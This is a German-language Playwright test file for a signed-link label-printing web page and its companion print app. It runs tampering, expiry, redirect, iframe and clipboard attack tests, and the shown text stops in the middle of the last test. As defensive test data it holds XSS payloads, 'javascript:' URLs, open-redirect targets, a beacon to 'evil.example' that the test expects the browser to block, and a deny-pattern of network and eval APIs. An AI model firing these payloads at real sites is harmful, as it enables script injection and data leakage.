"""Angriffs- und Funktionstests für die Druckseite. Aufruf: python3 tests/test_druck.py
Benutzt einen eigenen Testschlüssel, der echte private Schlüssel liegt nur in der App des Besitzers.
Benötigt: pip install playwright cryptography && playwright install chromium"""
import base64, functools, hashlib, http.server, json, os, pathlib, random, re, shutil, struct, sys, tempfile, threading, time, zlib
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.asymmetric.utils import decode_dss_signature
from playwright.sync_api import sync_playwright
SRC = pathlib.Path(__file__).parent.parent; W = pathlib.Path(tempfile.mkdtemp()) / 'x'; shutil.copytree(SRC, W, ignore=shutil.ignore_patterns('.git'))
b64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=').decode()
KEY, FREMD = ec.generate_private_key(ec.SECP256R1()), ec.generate_private_key(ec.SECP256R1()); n = KEY.public_key().public_numbers(); pub = {k: b64(v.to_bytes(32, 'big')) for k, v in (('x', n.x), ('y', n.y))}
s = (W / 'druck.js').read_text(); s, c = re.subn(r"x:'[\w-]{43}',y:'[\w-]{43}'", f"x:'{pub['x']}',y:'{pub['y']}'", s); assert c == 1; (W / 'druck.js').write_text(s)
sri = lambda f: 'sha384-' + base64.b64encode(hashlib.sha384(f.read_bytes()).digest()).decode()
h = (W / 'index.html').read_text()
for f in ('druck.css', 'druck.js', 'vendor/niimbot.js'): assert sri(SRC / f) in h, 'Prüfsumme veraltet: ' + f
neu = lambda t: t.replace(sri(SRC / 'druck.js'), sri(W / 'druck.js')); (W / 'index.html').write_text(neu(h)); hd = (W / 'druck/index.html').read_text(); (W / 'druck/index.html').write_text(neu(hd))
assert hd.replace('../', '').replace(" manifest-src 'self';", '').replace('<link rel="manifest" href="manifest.webmanifest">\n', '') == h, 'druck/index.html weicht von index.html ab'
class H(http.server.SimpleHTTPRequestHandler):
    log = []
    def log_message(self, *a): H.log.append(self.requestline)
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(H, directory=str(W))); threading.Thread(target=srv.serve_forever, daemon=True).start(); URL = f'http://127.0.0.1:{srv.server_port}/'
ONE = 72 * 354; R = random.Random(1); bild = lambda: bytes(R.choice((0, 0, 0, 255, 170)) for _ in range(ONE))
BACK = b'Abc123Abc123Abc123#karte-PK-00007'
def pack(bits, ver=2, size=1, cnt=1, t=None, back=BACK): return bytes([ver, size, cnt]) + struct.pack('>I', int(time.time() if t is None else t)) + bytes([len(back)]) + back + zlib.compress(bits)
def sign(d, k=KEY):
    r, s = decode_dss_signature(k.sign(d, ec.ECDSA(hashes.SHA256()))); return r.to_bytes(32, 'big') + s.to_bytes(32, 'big')
def link(d, sig=None): return '#v1.' + b64(d) + '.' + b64(sig or sign(d))
# Nachgebauter Drucker: antwortet wie ein B1 Pro und setzt die empfangenen Zeilen wieder zum Bild zusammen
BT = """(()=>{const P=window.__p={cmds:[],pages:[],id:%d,dead:%s};let cur=null,done=0,nf=null;
const say=(c,d)=>{let x=c^d.length;d.forEach(v=>x^=v);const u=new Uint8Array([0x55,0x55,c,d.length,...d,x,0xaa,0xaa]);setTimeout(()=>nf&&nf({target:{value:new DataView(u.buffer)}}),1)};
const rx=u=>{let i=u[0]===3?1:0;while(i<u.length){const c=u[i+2],l=u[i+3],d=[...u.slice(i+4,i+4+l)];i+=l+7;P.cmds.push(c);
 if(c===0xa5)say(0xb5,[0,0,0,0,0,0,0,0,0,0,0,3,2]);else if(c===0x40)say(0x48,[P.id>>8,P.id&255]);else if(c===0x21)say(0x31,[1]);else if(c===0x23)say(0x33,[1]);else if(c===0x01)say(0x02,[1]);
 else if(c===0x13){P.size=[d[0]<<8|d[1],d[2]<<8|d[3]];cur=new Uint8Array(P.size[0]*P.size[1]/8);say(0x14,[1])}
 else if(c===0x85){const r=d[0]<<8|d[1],n=d[5],b=d.slice(6);for(let k=0;k<n;k++)cur.set(b,(r+k)*b.length)}
 else if(c===0xe3){if(P.dead)return;P.pages.push(btoa(String.fromCharCode(...cur)));done++;say(0xe4,[1])}else if(c===0xa3)say(0xb3,[done>>8,done&255,100,100]);else if(c===0xf3)say(0xf4,[1])}};
const ch={properties:{writeWithoutResponse:true,write:true},startNotifications:async()=>{},addEventListener:(t,f)=>{nf=f},writeValueWithoutResponse:async v=>rx(new Uint8Array(v.buffer||v)),writeValue:async v=>rx(new Uint8Array(v.buffer||v)),writeValueWithResponse:async v=>rx(new Uint8Array(v.buffer||v))};
const g={connected:false,connect:async()=>{g.connected=true;return {getPrimaryService:async()=>({getCharacteristic:async()=>ch})}},disconnect(){g.connected=false}};
Object.defineProperty(navigator,'bluetooth',{value:{requestDevice:async q=>{P.asked=(P.asked||0)+1;P.q=q;if(P.deny)throw new DOMException('x','NotFoundError');return {name:'B1-TEST',gatt:g,addEventListener(){}}}}})})()"""
class Page:
    def __init__(s, b, h='', id=4097, dead='false'):
        s.c = b.new_context(viewport=dict(width=390, height=800)); s.c.add_init_script("window.__pwn=0"); s.c.add_init_script(BT % (id, dead)); s.p = s.c.new_page(); s.req = []; s.err = []
        s.p.on('request', lambda r: s.req.append(r.url)); s.p.on('pageerror', lambda e: s.err.append(str(e))); s.p.goto(URL + h); s.p.wait_for_timeout(250)
    def msg(s): return s.p.inner_text('#msg')
    def zu(s, was=''):
        z = s.p.evaluate("[document.querySelectorAll('canvas').length,document.querySelector('#go').hidden,window.__pwn,window.__p.asked||0,location.href]"); assert z == [0, True, 0, 0, URL], (was, z); return s.msg()
    def druck(s, ms=1500): s.p.click('#go'); s.p.wait_for_timeout(ms); return s.msg()
tests, res = [], []
def test(n): return lambda f: tests.append((n, f))
@test('Aufbau: keine Eingabefelder, kein Netz, kein Speicher, nur eigene Dateien')
def t(b):
    P = Page(b, link(pack(bild()))); assert P.p.evaluate("document.querySelectorAll('input,textarea,select,form,iframe,[contenteditable],a').length") == 0; assert all(u.startswith(URL) for u in P.req) and len(P.req) <= 7, P.req
    assert P.p.evaluate("[localStorage.length,sessionStorage.length,document.cookie]") == [0, 0, '']; assert P.p.evaluate('location.href') == URL and not any('v1.' in x for x in H.log)
    for f in ('druck.js', 'vendor/niimbot.js', 'index.html'):
        c = re.sub(r'/\*.*?\*/|^\s*(//|\*).*$|//[^\'"\n]*$', '', (W / f).read_text(), flags=re.S | re.M)
        if f == 'druck.js': assert c.count('KANAL.postMessage({t,von:ICH,an,h})') == 1 and c.count("new BroadcastChannel('etikett')") == 1 and not re.search(r"addEventListener\('message'|window\.onmessage|opener", c); c = c.replace('KANAL.postMessage(', '')
        assert not re.search(r'fetch\(|XMLHttpRequest|WebSocket|EventSource|sendBeacon|innerHTML|outerHTML|insertAdjacent|document\.write|\beval\(|new Function|postMessage|localStorage|importScripts|WebTransport|RTCPeer', c), f
@test('Echtes Etikett: angezeigt, gedruckt, Bildpunkte kommen unverändert beim Drucker an')
def t(b):
    x = bild(); P = Page(b, link(pack(x))); assert P.p.locator('canvas').count() == 1 and not P.p.evaluate('__p.asked||0'); m = P.druck(); assert 'Fertig' in m, m; q = P.p.evaluate('__p'); assert [base64.b64decode(v) for v in q['pages']] == [x] and q['size'] == [354, 576] and q['q']['filters'] == [{'namePrefix': 'B1'}], q['size']; assert not P.err, P.err
@test('Stapel: drei verschiedene Etiketten in richtiger Reihenfolge, Format 40 × 30')
def t(b):
    x = [bild() for _ in range(3)]; P = Page(b, link(pack(b''.join(x), cnt=3))); assert '3 Etiketten' in P.p.inner_text('#go'); assert 'Fertig' in P.druck(4000), P.msg(); assert [base64.b64decode(v) for v in P.p.evaluate('__p.pages')] == x
    y = bytes(R.randrange(256) for _ in range(59 * 354)); P = Page(b, link(pack(y, size=2))); assert 'Fertig' in P.druck(3000), P.msg(); assert base64.b64decode(P.p.evaluate('__p.pages')[0]) == y
@test('Fremde Unterschrift und unterschriebene fremde Daten werden abgelehnt')
def t(b):
    d = pack(bild()); assert 'Abgelehnt' in Page(b, link(d, sign(d, FREMD))).zu(); assert 'Abgelehnt' in Page(b, link(d, sign(pack(bild())))).zu(); assert 'Abgelehnt' in Page(b, link(d, bytes(64))).zu(); assert 'Abgelehnt' in Page(b, link(d, b'\xff' * 64)).zu()
@test('Jede Veränderung eines echten Links fällt auf (120 Stellen)')
def t(b):
    P = Page(b); d = pack(bild()); g = link(d); sig = sign(d)
    for i in list(range(8)) + [R.randrange(len(d)) for _ in range(72)]:
        m = bytearray(d); m[i] ^= 1 << R.randrange(8); P.p.evaluate('h=>{location.hash=h}', link(bytes(m), sig)); P.p.wait_for_timeout(25); assert 'Abgelehnt' in P.zu(i)
    for i in range(40):
        m = bytearray(sig); m[R.randrange(64)] ^= 1 << R.randrange(8); P.p.evaluate('h=>{location.hash=h}', link(d, bytes(m))); P.p.wait_for_timeout(25); assert 'Abgelehnt' in P.zu(i)
    P.p.evaluate('h=>{location.hash=h}', g); P.p.wait_for_timeout(150); assert P.p.locator('canvas').count() == 1
@test('Eingeschleuster Text, HTML und Skripte in der Adresse bewirken nichts')
def t(b):
    for h in ('#<img src=x onerror=window.__pwn=1>', '#javascript:window.__pwn=1', '#v1.<script>window.__pwn=1</script>.' + 'A' * 86, '#v1.__proto__.constructor', '#v1.' + 'A' * 40 + '.' + 'A' * 86, '#v2' + link(pack(bild()))[3:], '#' + 'A' * 300000, '#v1..', '#%00%ff', '#v1.' + 'A' * 17 + '.' + '_' * 86, link(pack(bild())) + '&x=1'): assert 'Abgelehnt' in Page(b, h).zu(h[:40])
    P = Page(b, '?label=<script>window.__pwn=1</script>&name=x'); assert P.p.evaluate("[document.querySelectorAll('canvas').length,window.__pwn]") == [0, 0]
@test('Auch mit gültiger Unterschrift: abgelaufen, falsches Format, falsche Menge, Speicherbombe')
def t(b):
    x = bild(); now = time.time(); assert 'abgelaufen' in Page(b, link(pack(x, t=now - 25 * 3600))).zu() and 'abgelaufen' in Page(b, link(pack(x, t=now + 3600))).zu()
    for d in (pack(x, ver=1), pack(x, ver=3), pack(x, size=0), pack(x, size=3), pack(x, size=255), pack(x, cnt=0), pack(x * 11, cnt=11), pack(x, cnt=2), pack(x[:-1]), pack(x + b'\0'), pack(bytes(100_000_000)), pack(x)[:-20], pack(x)[:8 + len(BACK)] + b'kein zlib', pack(x)[:12]): assert 'Abgelehnt' in Page(b, link(d)).zu(d[:3])
@test('Rückweg: nur zum eigenen Artefakt, nie zu fremden Adressen, Knopf und automatisches Schließen')
def t(b):
    x = bild()
    for z in (b'', b'https://evil.example/', b'//evil.example/#etiketten', b'../x#etiketten', b'javascript:alert(1)#etiketten', b'Abc123Abc123#andere', b'Abc123Abc123#karte-<b>', b'Abc123Abc123#etiketten\n', b'Abc123Abc123?x=1#etiketten', b'Abc123Abc123#karte-' + b'A' * 21, b'A' * 200): assert 'Abgelehnt' in Page(b, link(pack(x, back=z))).zu(z)
    P = Page(b, link(pack(x))); P.p.route('https://claude.ai/**', lambda r: r.fulfill(body='App')); P.p.evaluate('window.close=()=>{window.__zu=1}'); assert P.p.inner_text('#back') == 'Zurück zur Karte'; P.p.click('#back'); P.p.wait_for_url('https://claude.ai/artifact/Abc123Abc123Abc123#karte-PK-00007', timeout=3000)
    P = Page(b, link(pack(x, back=b'Abc123Abc123#etiketten'))); assert P.p.inner_text('#back') == 'Zurück zum Kartenbestand'
    for wie in ('drucken', 'knopf'):
        c = b.new_context(**({'user_agent': 'Mozilla/5.0 (Linux; Android 16) Chrome/149.0 Mobile'} if wie == 'drucken' else {})); c.add_init_script(BT % (4097, 'false')); p = c.new_page(); p.goto(URL + 'README.md'); p.set_content(f'<a target="_blank" rel="noopener noreferrer" href="{URL}{link(pack(x))}">x</a>')
        with c.expect_page() as i: p.click('a')
        q = i.value; q.wait_for_selector('#go:not([hidden])'); q.click('#go' if wie == 'drucken' else '#back'); p.wait_for_timeout(4000); assert q.is_closed() and len(c.pages) == 1, wie
    P = Page(b, link(pack(x)), dead='true'); P.p.evaluate("Niimbot.PAGE_ACK_MS=300;window.close=()=>{window.__zu=1};0"); assert 'nicht bestätigt' in P.druck(4000); assert not P.p.evaluate('window.__zu||0'), 'schließt trotz Fehler'
@test('Schutzregel des Browsers: eingeschleuste Skripte, HTML und Datenversand sind blockiert')
def t(b):
    P = Page(b, link(pack(bild()))); fort = []; P.p.route('https://evil.example/**', lambda r: (fort.append(1), r.abort())); k = len(H.log); r = P.p.evaluate("""async()=>{const o=[];const s=document.createElement('script');try{s.textContent='window.__pwn=1'}catch(e){o.push('skript')}document.body.append(s);try{document.body.insertAdjacentHTML('beforeend','<img src=x onerror="window.__pwn=1">')}catch(e){o.push('html')}
      try{await fetch('/x')}catch(e){o.push('fetch')}await new Promise(r=>setTimeout(()=>{try{(0,eval)('window.__pwn=1')}catch(e){o.push('eval')}r()},0));new Image().src='https://evil.example/?d=1';return o}"""); P.p.wait_for_timeout(200); assert set(r) == {'skript', 'html', 'fetch', 'eval'}, r; assert P.p.evaluate('window.__pwn') == 0 and len(H.log) == k; assert not fort, fort
@test('In fremde Seiten eingebettet: zeigt und druckt nichts')
def t(b):
    c = b.new_context(); p = c.new_page(); p.set_content(f'<iframe src="{URL}{link(pack(bild()))}" width=400 height=600></iframe>'); p.wait_for_timeout(500); f = p.frames[1]; assert f.evaluate("[document.querySelectorAll('canvas').length,document.querySelector('#go').hidden]") == [0, True]
@test('Startseite: leitet nur mit passender Kennung weiter, Einrichtung speichert die richtige Adresse')
def t(b):
    ID = 'Abc123Abc123Abc123'; j = (W / 'app/start.js').read_text(); k = re.sub(r"SHA='[0-9a-f]{64}'", "SHA='" + hashlib.sha256(ID.encode()).hexdigest() + "'", j); assert k != j; (W / 'app/start.js').write_text(k); h = (SRC / 'app/index.html').read_text(); assert sri(SRC / 'app/start.js') in h and sri(SRC / 'app/start.css') in h; (W / 'app/index.html').write_text(h.replace(sri(SRC / 'app/start.js'), sri(W / 'app/start.js')))
    def auf(x):
        c = b.new_context(viewport=dict(width=390, height=800)); p = c.new_page(); p.route('https://claude.ai/**', lambda r: r.fulfill(body='App')); p.goto(URL + 'app/' + x); p.wait_for_timeout(500); return p
    assert auf('#' + ID).url == 'https://claude.ai/artifact/' + ID
    for x in ('', '#', '#Abc123Abc123Abc124', '#https://evil.example', '#//evil.example', '#javascript:alert(1)', '#' + ID + '/../x', '#<img src=x>', '?neu', '?neu#Abc123Abc123Abc124', '?u=https://evil.example#x'): p = auf(x); assert p.url.startswith(URL) and 'nur den Kartenbestand' in p.inner_text('#msg') and not p.is_visible('#neu'), x
    p = auf('?neu#' + ID); assert p.url == URL + 'app/#' + ID and p.is_visible('#neu') and p.title() == 'Kartenbestand' and p.locator('input,form,textarea').count() == 0
    c = p.context.new_cdp_session(p); m = c.send('Page.getAppManifest'); assert not m['errors'] and [json.loads(m['data'])[k] for k in ('name', 'short_name', 'id')] == ['Karti', 'Karti', './'], m; f = [x['errorId'] for x in c.send('Page.getInstallabilityErrors')['installabilityErrors']]; assert set(f) <= {'in-incognito'}, f
    p.evaluate("dispatchEvent(Object.assign(new Event('beforeinstallprompt',{cancelable:true}),{prompt:async()=>{window.__inst=1}}))"); p.click('#inst'); assert p.evaluate('window.__inst') == 1
    q = p.context.new_page(); q.route('https://claude.ai/**', lambda r: r.fulfill(body='App')); q.goto(URL + 'app/'); q.wait_for_url('https://claude.ai/artifact/' + ID, timeout=3000)
    p.evaluate("localStorage.setItem('karti','https://evil.example')"); q.goto(URL + 'app/'); q.wait_for_timeout(400); assert q.url == URL + 'app/' and 'nur den Kartenbestand' in q.inner_text('#msg')
    p.click('#auf'); p.wait_for_url('https://claude.ai/artifact/' + ID, timeout=3000)
@test('Drucker: ohne Tipp keine Verbindung, falsches Modell und Abbruch drucken nicht, Fehler werden gemeldet')
def t(b):
    P = Page(b, link(pack(bild()))); P.p.wait_for_timeout(500); assert not P.p.evaluate('__p.asked||0'); P.p.evaluate('__p.deny=1'); assert 'Kein Drucker' in P.druck(300) and not P.p.evaluate('__p.cmds.length') and P.p.is_enabled('#go')
    P = Page(b, link(pack(bild())), id=4096); m = P.druck(); assert 'kein NIIMBOT B1 Pro' in m and 1 not in P.p.evaluate('__p.cmds'), (m, P.p.evaluate('__p.cmds'))
    P = Page(b, link(pack(bild())), dead='true'); P.p.evaluate('Niimbot.PAGE_ACK_MS=300'); assert 'nicht bestätigt' in P.druck(3500), P.msg()
OHNE = "Object.defineProperty(navigator,'bluetooth',{value:undefined});window.__cl='';window.__pr='granted';Object.defineProperty(navigator,'clipboard',{value:{writeText:async t=>{window.__cl=t},readText:async()=>{if(window.__nein)throw new DOMException('x','NotAllowedError');return window.__cl}}});navigator.permissions.query=async()=>({state:window.__pr});"
MIT = BT % (4097, 'false') + ';' + OHNE.split(';', 1)[1]
def auf(b, h='', app=False, js=OHNE, ua=None):
    c = b.new_context(viewport=dict(width=390, height=800), **({'user_agent': ua} if ua else {})); c.add_init_script('window.__pwn=0;' + js); p = c.new_page(); p.goto(URL + ('druck/' if app else '') + h); p.wait_for_timeout(300); return p
sicht = lambda p: p.evaluate("[...document.querySelectorAll('button')].filter(b=>!b.hidden).map(b=>b.id)")
ANDROID = 'Mozilla/5.0 (Android 16; Mobile; rv:149.0) Gecko/149.0 Firefox/149.0'
@test('Ohne Bluetooth: Weitergabe nur für geprüfte Etiketten, Link führt unverändert zur Druck-App')
def t(b):
    l = link(pack(bild())); p = auf(b, l); assert sicht(p) == ['chrome', 'copy', 'back'] and p.inner_text('#chrome') == 'In der Druck-App öffnen', sicht(p); assert p.url == URL
    p.click('#copy'); assert p.evaluate('__cl') == URL + 'druck/' + l and 'kopiert' in p.inner_text('#msg')
    p.evaluate("__cl=''"); p.click('#chrome'); p.wait_for_timeout(500); assert p.evaluate('__cl') == URL + 'druck/' + l and p.url == URL and p.locator('canvas').count() == 1
    d = pack(bild())
    for x in (link(d, sign(d, FREMD)), link(pack(bild(), t=time.time() - 25 * 3600)), '#v1.x', ''): p = auf(b, x); assert sicht(p) == [], x[:20]
    for a in (False, True):
        p = auf(b, l, app=a, ua=ANDROID); assert p.inner_text('#chrome') == 'In Chrome öffnen'; cd = p.context.new_cdp_session(p); cd.send('Page.enable'); z = []; cd.on('Page.frameRequestedNavigation', lambda e: z.append(e['url'])); cd.on('Page.frameScheduledNavigation', lambda e: z.append(e['url'])); p.click('#chrome'); p.wait_for_timeout(400)
        assert z and z[0] == 'intent' + URL[4:] + 'druck/' + l + '#Intent;scheme=https;package=com.android.chrome;end', z; assert p.locator('canvas').count() == 1
    d = pack(bytes(R.randrange(256) for _ in range(ONE)), t=time.time()); p = auf(b, link(d), ua=ANDROID); assert ('chrome' in sicht(p)) == (len(link(d)) <= 24000)
@test('Druck-App: holt das Etikett ab, prüft es genauso und druckt es unverändert')
def t(b):
    x = bild(); g = URL + 'druck/' + link(pack(x)); d = pack(bild())
    p = auf(b, app=True, js=MIT); assert sicht(p) == ['hol'] and not p.evaluate('__p.asked||0'); p.evaluate('t=>{__cl=t}', g); p.wait_for_timeout(200); assert p.locator('canvas').count() == 0, 'liest ohne Aufruf'
    for ruf in ('#web%2Betikett%3Ahol', '#web+etikett:hol'):
        p.evaluate('t=>{__cl=t}', g); p.evaluate('h=>{location.hash=h}', ruf); p.wait_for_timeout(400); assert p.locator('canvas').count() == 1 and sicht(p) == ['go'] and p.url == URL + 'druck/', sicht(p)
    p.click('#go'); p.wait_for_timeout(1000); assert 'Fertig' in p.inner_text('#msg'); assert [base64.b64decode(v) for v in p.evaluate('__p.pages')] == [x]
    p = auf(b, app=True, js=MIT + "window.__pr='prompt';"); p.evaluate('t=>{__cl=t}', g); p.evaluate("location.hash='#web%2Betikett%3Ahol'"); p.wait_for_timeout(300); assert p.locator('canvas').count() == 0; p.click('#hol'); p.wait_for_timeout(300); assert sicht(p) == ['go']
    p.evaluate("location.hash='#web%2Betikett%3Ahol'"); p.wait_for_timeout(200); p.evaluate('__nein=1'); p.click('#hol'); assert 'Erlaube' in p.inner_text('#msg')
    p = auf(b, app=True, js=MIT); p.evaluate('t=>{__cl=t}', g); p.evaluate("location.hash='#web%2Betikett%3Ahol'"); p.wait_for_timeout(300); assert p.evaluate('__cl') == '', 'Druckauftrag bleibt liegen'
    p = auf(b, app=True, js=MIT); p.evaluate("__cl='privat';location.hash='#web%2Betikett%3Ahol'"); p.wait_for_timeout(300); assert p.evaluate('__cl') == 'privat', 'fremder Inhalt gelöscht'
    for z in ('', 'geheimes Passwort', 'javascript:window.__pwn=1', '<img src=x onerror=window.__pwn=1>', 'https://evil.example/', 'https://evil.example/#v1.<b>.x', link(pack(x)), g + '\nx', 'x ' + g, 'A' * 5_000_000, URL + 'druck/' + link(d, sign(d, FREMD)), URL + 'druck/' + link(pack(x, t=time.time() - 25 * 3600)), URL + 'druck/' + link(pack(x, back=b'https://evil.example/'))):
        p = auf(b, app=True, js=MIT); p.evaluate('t=>{__cl=t}', z); p.evaluate("location.hash='#web%2Betikett%3Ahol'"); p.wait_for_timeout(250); m = p.inner_text('#msg'); assert sicht(p) == ['hol'] and p.locator('canvas').count() == 0 and p.evaluate('[__pwn,__p.asked||0]') == [0, 0] and p.get_attribute('#msg', 'class') == 'err', z[:40]; assert not z or z[:12] not in m or z[:5] == 'https', m
    for z in ('#web%2Betikett%3A<img src=x onerror=window.__pwn=1>', '#web%2Betikett%3A' + link(pack(x))[1:]): p = auf(b, z, app=True, js=MIT); assert p.locator('canvas').count() == 0 and p.evaluate('__pwn') == 0
    p = auf(b, '#web%2Betikett%3Ahol', js=MIT); assert sicht(p) == [], 'nur die Druck-App liest die Zwischenablage'
@test('Druck-App in fremde Seite eingebettet: liest die Zwischenablage nie, auch nicht bei erzwungenem Klick')
def t(b):
    c = b.new_context(); c.add_init_script(MIT + "window.__les=0;navigator.clipboard.readText=async()=>{window.__les++;return ''};"); p = c.new_page(); p.set_content(f'<iframe allow="clipboard-read;clipboard-write;bluetooth" src="{URL}druck/#web%2Betikett%3Ahol" width=400 height=600></iframe>'); p.wait_for_timeout(500); f = p.frames[1]
    assert f.evaluate("[...document.querySelectorAll('button')].every(b=>b.hidden)"); f.evaluate("document.querySelector('#hol').click()"); p.wait_for_timeout(200); assert f.evaluate('__les') == 0
@test('Weitergabe: Aufruf der Druck-App enthält keine Daten, Android-Verweis nennt Chrome fest')
def t(b):
    q = (W / 'druck.js').read_text(); assert re.findall(r"'web\+etikett:[^']*'", q) == ["'web+etikett:hol'"] and "package=com.android.chrome;end'" in q and 'browser_fallback_url' not in q; assert set(re.findall(r'clipboard\.(\w+)\(([^)]*)\)', q)) == {('writeText', 'ZIEL+job.h'), ('writeText', "''"), ('readText', '')}
@test('Druck-App: läuft ein Druck, unterbricht ihn kein neuer Aufruf')
def t(b):
    x = bild(); p = auf(b, link(pack(x)), app=True, js=MIT); p.evaluate("__cl='x';document.querySelector('#go').click();location.hash='#web%2Betikett%3Ahol'"); p.wait_for_timeout(1000); assert 'kein Etikett' in p.inner_text('#msg') and len(p.evaluate('__p.pages')) == 1 and p.url == URL + 'druck/'
@test('Druck-App bleibt offen: Drucker nur einmal wählen, weitere geprüfte Etiketten drucken sofort, nie doppelt')
def t(b):
    ruf = lambda p, z, ms=900: (p.evaluate('t=>{__cl=t}', z), p.evaluate("location.hash='#web%2Betikett%3Ahol'"), p.wait_for_timeout(ms)); g = lambda x, **k: URL + 'druck/' + link(pack(x, **k)); n = lambda p: len(p.evaluate('__p.pages')); x, y, z = bild(), bild(), bild(); d = pack(z)
    p = auf(b, app=True, js=MIT + "window.__zu=0;window.close=()=>{window.__zu++};"); ruf(p, g(x)); assert n(p) == 0 and not p.evaluate('__p.asked||0'), 'erster Druck braucht einen Tipp'
    p.click('#go'); p.wait_for_timeout(2600); assert n(p) == 1 and p.evaluate('__zu') == 0 and 'offen' in p.inner_text('#msg')
    gy = g(y); ruf(p, gy); assert n(p) == 2 and p.evaluate('__p.asked') == 1 and [base64.b64decode(v) for v in p.evaluate('__p.pages')] == [x, y]
    ruf(p, gy); assert n(p) == 2 and 'gerade gedruckt' in p.inner_text('#msg'); p.click('#go'); p.wait_for_timeout(900); assert n(p) == 3
    for f in ('privat', URL + 'druck/' + link(d, sign(d, FREMD)), g(z, t=time.time() - 25 * 3600), URL + link(d)): ruf(p, f, 400); assert n(p) == 3 and p.get_attribute('#msg', 'class') == 'err', f[:40]
    p.evaluate("navigator.bluetooth.requestDevice({}).then(d=>d.gatt.disconnect())"); p.wait_for_timeout(50); ruf(p, g(z)); assert n(p) == 4 and p.evaluate('__p.asked') == 1, 'nach Verbindungsabbruch ohne neue Auswahl'
    p.evaluate("Niimbot.PAGE_ACK_MS=300;__p.dead=true"); ruf(p, g(x), 3500); assert n(p) == 4 and 'nicht bestätigt' in p.inner_text('#msg'); p.evaluate("__p.dead=false"); ruf(p, g(y)); assert n(p) == 4, 'nach einem Fehler nie von selbst'; p.click('#go'); p.wait_for_timeout(900); assert n(p) == 5 and p.evaluate('__p.asked') == 2
    p = auf(b, link(pack(x)), app=True, js=MIT); p.evaluate('t=>{__cl=t}', g(y)); p.evaluate("document.querySelector('#go').click();location.hash='#web%2Betikett%3Ahol'"); p.wait_for_timeout(2000); assert [base64.b64decode(v) for v in p.evaluate('__p.pages')] == [x, y], 'während des Drucks angeklickt'
    p = auf(b, link(pack(x)), app=True, js=MIT + "window.__zu=0;window.close=()=>{window.__zu++};", ua='Mozilla/5.0 (Linux; Android 16) Chrome/149.0 Mobile'); p.click('#go'); p.wait_for_timeout(2300); assert p.evaluate('__zu') == 1, 'Handy schließt wie bisher'
class Zwei:
    """App-Seite mit Links in neue Tabs (wie im Artefakt, noopener), alle Tabs im selben Browser"""
    def __init__(s, b, js='', ua=None):
        s.c = b.new_context(**({'user_agent': ua} if ua else {})); s.c.add_init_script('if(!window.__p){' + BT % (4097, 'false') + ';' + js + '}'); s.a = s.c.new_page(); s.a.goto(URL + 'README.md')
    def klick(s, h, ms=1300):
        s.a.set_content(f'<a target="_blank" rel="noopener noreferrer" href="{URL}{h}">x</a>')
        with s.c.expect_page() as i: s.a.click('a')
        i.value.on('pageerror', lambda e: print('       Seitenfehler', e)); s.a.wait_for_timeout(ms); return i.value
    def erste(s, x): q = s.klick(link(pack(x))); assert not q.evaluate('__p.asked||0'); q.click('#go'); q.wait_for_timeout(1300); return q
seiten = lambda q: [base64.b64decode(v) for v in q.evaluate('__p.pages')]
@test('Druck im Hintergrund: offene Druckseite übernimmt weitere Etiketten, neuer Tab schließt sich, Reihenfolge stimmt')
def t(b):
    B = [bild() for _ in range(7)]; Z = Zwei(b); q = Z.erste(B[0]); assert seiten(q) == B[:1] and not q.is_closed() and 'Lass diesen Tab offen' in q.inner_text('#msg') and 'bereit' in q.title() and q.is_hidden('#back')
    l = link(pack(B[1])); n = Z.klick(l); assert n.is_closed() and seiten(q) == B[:2] and q.evaluate('__p.asked') == 1 and len(Z.c.pages) == 2 and q.url == URL
    for x in B[2:6]: Z.klick(link(pack(x)), 120)
    Z.a.wait_for_timeout(6000); assert seiten(q) == B[:6] and len(Z.c.pages) == 2, len(seiten(q))
    l = link(pack(B[6])); Z.klick(l, 300); Z.klick(l, 2500); assert seiten(q) == B, 'Doppelklick'; Z.a.wait_for_timeout(1500); Z.klick(l); assert seiten(q) == B + B[6:], 'gewollter Nachdruck'
@test('Druck im Hintergrund: gefälschte, abgelaufene und fremde Nachrichten drucken nichts')
def t(b):
    Z = Zwei(b); x = bild(); q = Z.erste(x); d = pack(bild())
    for h in (link(d, sign(d, FREMD)), link(pack(bild(), t=time.time() - 25 * 3600)), '#v1.x'): n = Z.klick(h, 900); assert not n.is_closed() and n.get_attribute('#msg', 'class') == 'err'; n.close()
    m = Z.c.new_page(); m.goto(URL); m.evaluate("""async L=>{const k=new BroadcastChannel('etikett');let id='';k.onmessage=e=>{if(e.data.t==='da')id=e.data.von};k.postMessage({t:'wer',von:'z'});await new Promise(r=>setTimeout(r,300));if(!id)throw 1;
      for(const v of [null,1,'x',{},{t:'etikett'},{t:'wer'},{t:{},von:{}}])k.postMessage(v);for(const h of L)k.postMessage({t:'etikett',von:'z',an:id,h});k.postMessage({t:'etikett',von:'z',an:id,h:{}});k.postMessage({t:'etikett',von:'z',an:id});k.postMessage({t:'etikett',von:'z',an:'falsch',h:L[0]})}""", [link(d, sign(d, FREMD)), link(pack(bild(), t=time.time() - 25 * 3600)), '#<img src=x onerror=alert(1)>', 'A' * 300000]); m.wait_for_timeout(800); assert seiten(q) == [x]
    m.close(); y = bild(); assert Z.klick(link(pack(y))).is_closed() and seiten(q) == [x, y], 'nach Unsinn weiter bereit'
@test('Druck im Hintergrund: Fehler bleibt sichtbar, danach druckt nichts von selbst, Abgelegtes geht nicht verloren')
def t(b):
    B = [bild() for _ in range(5)]; Z = Zwei(b); q = Z.erste(B[0]); q.evaluate('Niimbot.PAGE_ACK_MS=1200;__p.dead=true'); Z.klick(link(pack(B[1])), 200); Z.klick(link(pack(B[2])), 5000)
    assert 'Nicht gedruckt' in q.title() and 'warten noch 1' in q.inner_text('#msg'), (q.title(), q.inner_text('#msg')); n = Z.klick(link(pack(B[3]))); assert not n.is_closed() and 'hängen geblieben' in n.inner_text('#msg') and n.is_visible('#go') and not n.evaluate('__p.asked||0')
    q.evaluate('__p.dead=false'); q.click('#go'); q.wait_for_timeout(2500); assert seiten(q) == B[:3], len(seiten(q)); assert Z.klick(link(pack(B[4]))).is_closed() and seiten(q)[-1] == B[4]
    q.close(); n = Z.klick(link(pack(B[0]))); assert not n.is_closed() and 'dann tippen' in n.inner_text('#msg'), 'ohne offene Druckseite wie beim ersten Mal'
@test('Druck im Hintergrund: am Handy unverändert, kein Kanal')
def t(b):
